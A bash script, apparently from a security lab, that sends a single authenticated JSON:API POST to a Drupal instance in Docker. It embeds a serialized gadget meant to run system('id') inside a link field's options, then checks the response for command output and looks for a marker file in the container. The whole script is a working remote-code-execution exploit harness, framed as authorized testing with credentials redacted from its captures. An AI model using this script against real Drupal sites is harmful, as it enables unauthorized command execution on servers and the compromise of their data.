#!/usr/bin/env bash
# jsonapi-post.sh <token> <port> — ONE JSON:API POST with the authorized
# system("id") gadget; writes a capture (request line/headers redacted + response)
# into $OUT, then reports marker/node state. No shell, no redirection in the payload.
set -uo pipefail
T="${1:?token}"; PORT="${2:?port}"; OUT="${3:?outdir}"
HERE="$(cd "$(dirname "$0")" && pwd)"
mkdir -p "$OUT"
GADGET_FILE="$HERE/gadget-id.txt"
TOKEN_B64=$(printf "%s" "admin:${D8_ADMIN_PASS:?D8_ADMIN_PASS must be set (lab secrets.env)}" | base64 -w0)

python3 - "$GADGET_FILE" "$T" > "$OUT/payload.json" <<'PY'
import json, sys
gad = open(sys.argv[1], 'rb').read().strip().decode('utf-8')
tok = sys.argv[2]
body = {"data": {"type": "node--article", "attributes": {
    "title": f"rq-gd4-jsonapi-{tok}",
    "field_link": {"uri": "http://example.com/rq-gd4-jsonapi", "options": gad}}}}
open('/tmp/gd4-jsonapi-body.json', 'w').write(json.dumps(body))
print(json.dumps(body))
PY

code=$(curl -s -D "$OUT/response-head.txt" -o "$OUT/response-body.txt" -w '%{http_code}' \
  -H "Content-Type: application/vnd.api+json" -H "Accept: application/vnd.api+json" \
  -H "Authorization: Basic $TOKEN_B64" \
  -X POST --data-binary @/tmp/gd4-jsonapi-body.json "http://127.0.0.1:$PORT/jsonapi/node/article")
echo "$code" > "$OUT/status.txt"
{
  printf 'POST http://127.0.0.1:%s/jsonapi/node/article HTTP/1.1\n' "$PORT"
  printf 'Content-Type: application/vnd.api+json\nAccept: application/vnd.api+json\n'
  printf 'Authorization: <redacted:D110>\n'
  printf 'Content-Length: %s\n\n' "$(wc -c < /tmp/gd4-jsonapi-body.json)"
  printf '### body (verbatim; NUL bytes shown as \\u0000 by JSON)\n'
  cat "$OUT/payload.json"; printf '\n'
} > "$OUT/request.txt"
sed -i -E 's/^(Set-Cookie|X-Drupal-Cache|X-Drupal-Dynamic-Cache):.*/\1: <redacted>/I' "$OUT/response-head.txt" 2>/dev/null || true

echo "status=$code"
echo "body_sha256=$(sha256sum "$OUT/response-body.txt" | cut -d' ' -f1)"
echo "headers_sha256=$(sha256sum "$OUT/response-head.txt" | cut -d' ' -f1)"
echo "payload_sha256=$(sha256sum "$OUT/payload.json" | cut -d' ' -f1)"
grep -o 'uid=[0-9]*([^)]*) gid=[0-9]*([^)]*) groups=[0-9]*([^)]*)' "$OUT/response-body.txt" | head -2
echo "marker=$(docker exec armu-$T sh -c 'test -e /tmp/rq-c1-poc-marker && echo PRESENT || echo ABSENT')"
